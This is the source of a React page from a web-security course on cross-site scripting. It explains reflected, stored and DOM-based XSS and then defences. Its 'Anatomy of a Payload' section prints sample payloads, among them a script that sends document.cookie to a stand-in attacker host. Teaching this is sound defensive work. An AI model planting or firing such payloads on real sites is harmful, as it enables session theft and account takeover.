import { Shield, Lock, Code2, AlertTriangle, Bug, Eye, Zap } from 'lucide-react';
import { InfoBox } from '../../components/ui/InfoBox';
import { FlowDiagram } from '../../components/diagrams/FlowDiagram';
import type { FlowDiagram as FlowDiagramType } from '../../types';
import { TopicLayout } from '../../components/layouts/TopicLayout';
import { Card, CardHeader, CardTitle, CardContent } from '@/components/ui/card';
import { Badge } from '@/components/ui/badge';
import { cn } from '@/lib/utils';

const XSS = () => {
    // Flow Diagrams Definitions
    const reflectedXSSFlow: FlowDiagramType = {
        id: 'reflected-xss',
        title: 'Reflected XSS Flow',
        description: 'Attack data is reflected off the web server to the victim',
        nodes: [
            { id: 'attacker', label: 'Attacker', type: 'source' },
            { id: 'victim', label: 'Victim', type: 'result' },
            { id: 'server', label: 'Web Server', type: 'defense' },
        ],
        edges: [
            { from: 'attacker', to: 'victim', label: 'Sends Link', type: 'normal' },
            { from: 'victim', to: 'server', label: 'Requests Link', type: 'normal' },
            { from: 'server', to: 'victim', label: 'Reflects Script', type: 'attack' },
        ],
    };

    const storedXSSFlow: FlowDiagramType = {
        id: 'stored-xss',
        title: 'Stored XSS Flow',
        description: 'Attack script is permanently stored on the server',
        nodes: [
            { id: 'attacker', label: 'Attacker', type: 'source' },
            { id: 'server', label: 'Database', type: 'defense' },
            { id: 'victim', label: 'Victim', type: 'result' },
        ],
        edges: [
            { from: 'attacker', to: 'server', label: 'Injects Script', type: 'attack' },
            { from: 'server', to: 'victim', label: 'Serves Script', type: 'attack' },
        ],
    };

    const domXssFlow: FlowDiagramType = {
        id: 'dom-xss-flow',
        title: 'DOM-Based XSS Flow',
        description: 'Client-side JavaScript creates the vulnerability',
        nodes: [
            { id: 'attacker', label: 'Attacker', type: 'source' },
            { id: 'url', label: 'Malicious URL', type: 'attack' },
            { id: 'browser', label: 'Victim Browser', type: 'result' },
            { id: 'dom', label: 'DOM Manipulation', type: 'attack' },
        ],
        edges: [
            { from: 'attacker', to: 'url', label: 'Crafts URL', type: 'normal' },
            { from: 'url', to: 'browser', label: 'User Clicks Link', type: 'normal' },
            { from: 'browser', to: 'dom', label: 'JS Reads URL', type: 'allowed' },
            { from: 'dom', to: 'browser', label: 'Writes to DOM', type: 'allowed' },
        ],
    };

    return (
        <TopicLayout
            title="Cross-Site Scripting (XSS)"
            description="Master the most common web vulnerability where attackers inject malicious scripts into otherwise trusted websites."
            icon={<Code2 className="h-8 w-8" />}
            category="Web Attacks"
            readTime="12 min read"
            difficulty="Intermediate"
            prevTopic={{ name: "Browser Security", path: "/browser-security" }}
            nextTopic={{ name: "CSRF", path: "/csrf" }}
        >
            {/* Core Concept */}
            <div className="space-y-8 animate-slide-up">
                <div className="flex items-center gap-4">
                    <div className="p-3 bg-primary/10 rounded-2xl text-primary">
                        <Eye className="h-6 w-6" />
                    </div>
                    <h2 className="text-3xl font-bold tracking-tight">The Core Vulnerability</h2>
                </div>
                <p className="text-xl text-text-muted leading-relaxed font-medium">
                    XSS occurs when an application includes untrusted data in a web page without proper validation or escaping. 
                    This allows an attacker to execute malicious JavaScript in the victim's browser, bypassing the 
                    <span className="text-primary font-bold mx-1">Same-Origin Policy</span>.
                </p>
                <div className="grid md:grid-cols-3 gap-6">
                    {[
                        { title: "Identity Theft", desc: "Stealing session cookies and sensitive tokens", icon: <Lock className="h-6 w-6" />, color: "text-blue-500" },
                        { title: "Data Exfiltration", desc: "Accessing private user information and secrets", icon: <Bug className="h-6 w-6" />, color: "text-red-500" },
                        { title: "Account Takeover", desc: "Performing privileged actions as the victim", icon: <Zap className="h-6 w-6" />, color: "text-amber-500" }
                    ].map((item, i) => (
                        <Card key={i} className="border-border/50 bg-bg-elevated/50 shadow-lg hover:shadow-xl transition-all duration-300">
                            <CardContent className="pt-8 space-y-4">
                                <div className={cn("p-3 w-fit rounded-2xl bg-current/10", item.color)}>{item.icon}</div>
                                <h4 className="text-lg font-bold">{item.title}</h4>
                                <p className="text-sm text-text-muted font-medium leading-relaxed">{item.desc}</p>
                            </CardContent>
                        </Card>
                    ))}
                </div>
            </div>

            {/* Types of XSS */}
            <div className="space-y-16 py-8">
                <div className="space-y-4 text-center max-w-2xl mx-auto">
                    <h2 className="text-4xl font-extrabold tracking-tight">Three Faces of XSS</h2>
                    <p className="text-text-muted text-lg font-medium">Not all XSS attacks are delivered the same way. Understanding the differences is key to building robust defenses.</p>
                </div>

                <div className="space-y-24">
                    {/* Reflected */}
                    <div className="space-y-8 group">
                        <div className="flex flex-col md:flex-row md:items-center justify-between gap-4">
                            <div className="space-y-2">
                                <Badge className="bg-orange-500 hover:bg-orange-600 px-4 py-1 rounded-full font-bold text-[10px] tracking-widest uppercase">Most Common</Badge>
                                <h3 className="text-3xl font-bold tracking-tight group-hover:text-primary transition-colors">1. Reflected XSS</h3>
                            </div>
                        </div>
                        <p className="text-lg text-text-muted font-medium leading-relaxed max-w-3xl">
                            The malicious script is "reflected" off a web application to the victim's browser. 
                            It usually targets high-value users via social engineering.
                        </p>
                        <Card className="border-border/50 bg-bg-elevated/30 backdrop-blur-sm overflow-hidden shadow-2xl">
                           <CardContent className="p-8 md:p-12">
                              <FlowDiagram diagram={reflectedXSSFlow} />
                           </CardContent>
                        </Card>
                        <InfoBox type="warning" title="Delivery Mechanism">
                            Reflected XSS typically requires the victim to click a specially crafted link in an email or message.
                        </InfoBox>
                    </div>

                    {/* Stored */}
                    <div className="space-y-8 group">
                        <div className="flex flex-col md:flex-row md:items-center justify-between gap-4">
                            <div className="space-y-2">
                                <Badge className="bg-red-500 hover:bg-red-600 px-4 py-1 rounded-full font-bold text-[10px] tracking-widest uppercase">Highest Risk</Badge>
                                <h3 className="text-3xl font-bold tracking-tight group-hover:text-primary transition-colors">2. Stored (Persistent) XSS</h3>
                            </div>
                        </div>
                        <p className="text-lg text-text-muted font-medium leading-relaxed max-w-3xl">
                            The attack script is permanently stored on the server. Every user who views the compromised page executes the script automatically.
                        </p>
                        <Card className="border-border/50 bg-bg-elevated/30 backdrop-blur-sm overflow-hidden shadow-2xl">
                           <CardContent className="p-8 md:p-12">
                              <FlowDiagram diagram={storedXSSFlow} />
                           </CardContent>
                        </Card>
                    </div>

                    {/* DOM */}
                    <div className="space-y-8 group">
                        <div className="flex flex-col md:flex-row md:items-center justify-between gap-4">
                            <div className="space-y-2">
                                <Badge variant="secondary" className="px-4 py-1 rounded-full font-bold text-[10px] tracking-widest uppercase">Client-Side Only</Badge>
                                <h3 className="text-3xl font-bold tracking-tight group-hover:text-primary transition-colors">3. DOM-Based XSS</h3>
                            </div>
                        </div>
                        <p className="text-lg text-text-muted font-medium leading-relaxed max-w-3xl">
                            The vulnerability exists entirely in the client-side code. The server is never even aware the attack is taking place.
                        </p>
                        <Card className="border-border/50 bg-bg-elevated/30 backdrop-blur-sm overflow-hidden shadow-2xl">
                           <CardContent className="p-8 md:p-12">
                              <FlowDiagram diagram={domXssFlow} />
                           </CardContent>
                        </Card>
                    </div>
                </div>
            </div>

            {/* Attack Examples */}
            <div className="space-y-12 py-16">
                <div className="text-center space-y-4">
                    <h2 className="text-4xl font-extrabold tracking-tight">Anatomy of a Payload</h2>
                    <p className="text-text-muted text-lg font-medium">Common techniques attackers use to bypass filters and execute code.</p>
                </div>
                <div className="grid md:grid-cols-2 gap-8">
                    {[
                        { title: "Basic Alert", code: "<script>alert('XSS')</script>", desc: "The classic 'Hello World' of XSS to prove execution." },
                        { title: "Exfiltration", code: "<script>fetch('https://atk.com?c='+document.cookie)</script>", desc: "Stealing session cookies for account hijacking." },
                        { title: "Event Handler", code: '<img src=x onerror="alert(\'XSS\')" />', desc: "Bypassing script tag filters using event attributes." },
                        { title: "SVG Vector", code: '<svg onload="alert(\'XSS\')" />', desc: "Modern vector using SVG's XML-based structure." }
                    ].map((item, i) => (
                        <Card key={i} className="border-border/50 bg-bg-elevated/50 overflow-hidden shadow-xl hover:border-primary/30 transition-all">
                            <CardHeader className="bg-primary/5 py-5 px-8 border-b border-border/50 flex flex-row items-center justify-between">
                                <CardTitle className="text-sm font-extrabold uppercase tracking-[0.2em] text-primary">{item.title}</CardTitle>
                                <div className="h-2 w-2 rounded-full bg-primary/40 animate-pulse" />
                            </CardHeader>
                            <CardContent className="p-0">
                                <div className="p-6 bg-black/5 dark:bg-white/5 font-mono text-sm overflow-x-auto">
                                    <code>{item.code}</code>
                                </div>
                                <div className="p-6 text-sm text-text-muted font-medium border-t border-border/50 bg-bg/20">
                                    {item.desc}
                                </div>
                            </CardContent>
                        </Card>
                    ))}
                </div>
            </div>

            {/* Advanced Defense Section */}
            <div className="relative p-12 md:p-20 rounded-[4rem] bg-primary text-primary-foreground overflow-hidden shadow-2xl shadow-primary/20">
                <div className="absolute top-0 right-0 p-12 opacity-10">
                    <Shield className="h-64 w-64" />
                </div>
                <div className="relative z-10 space-y-12">
                    <div className="space-y-4">
                        <h2 className="text-4xl md:text-5xl font-extrabold tracking-tight">The Defensive Fortress</h2>
                        <p className="text-xl text-primary-foreground/80 font-medium max-w-2xl">Building multiple layers of protection to ensure XSS never reaches your users.</p>
                    </div>
                    
                    <div className="grid md:grid-cols-2 gap-12">
                        <div className="space-y-6">
                            <h4 className="text-2xl font-bold border-b border-white/20 pb-4">Essential Strategies</h4>
                            <ul className="space-y-6">
                                {[
                                    { t: "Contextual Encoding", d: "Convert characters like < and > into &lt; and &gt; based on where they appear." },
                                    { t: "Content Security Policy", d: "A powerful safety net that restricts which scripts can execute." },
                                    { t: "HttpOnly Cookies", d: "Prevent JavaScript from accessing sensitive session data entirely." },
                                    { t: "Modern Frameworks", d: "Use React or Vue which automatically escape data by default." }
                                ].map((item, i) => (
                                    <li key={i} className="flex gap-4">
                                        <div className="mt-1 h-6 w-6 rounded-full bg-white/20 flex-shrink-0 flex items-center justify-center">
                                            <CheckCircle2 className="h-4 w-4" />
                                        </div>
                                        <div className="space-y-1">
                                            <div className="font-bold text-lg">{item.t}</div>
                                            <p className="text-primary-foreground/70 text-sm font-medium">{item.d}</p>
                                        </div>
                                    </li>
                                ))}
                            </ul>
                        </div>
                        <div className="space-y-6 bg-white/10 p-8 rounded-3xl backdrop-blur-xl border border-white/20">
                            <h4 className="text-2xl font-bold flex items-center gap-3">
                                <AlertTriangle className="h-6 w-6" />
                                The Golden Rule
                            </h4>
                            <p className="text-lg font-medium leading-relaxed italic">
                                "Never trust user input. Always encode on output, and always treat the DOM as a hostile environment."
                            </p>
                            <div className="pt-6 space-y-4">
                                <div className="text-sm font-bold uppercase tracking-widest opacity-60">Developer Pro-Tip</div>
                                <p className="text-sm leading-relaxed font-medium">
                                    Avoid using <code className="bg-white/10 px-2 py-0.5 rounded text-white">dangerouslySetInnerHTML</code> or 
                                    <code className="bg-white/10 px-2 py-0.5 rounded text-white">eval()</code>. These are the most common entry points for modern XSS.
                                </p>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </TopicLayout>
    );
};

// Internal components for clean code
const CheckCircle2 = ({ className }: { className?: string }) => (
    <svg 
        className={className} 
        xmlns="http://www.w3.org/2000/svg" 
        width="24" 
        height="24" 
        viewBox="0 0 24 24" 
        fill="none" 
        stroke="currentColor" 
        strokeWidth="3" 
        strokeLinecap="round" 
        strokeLinejoin="round"
    >
        <path d="M20 6 9 17l-5-5" />
    </svg>
);

export default XSS;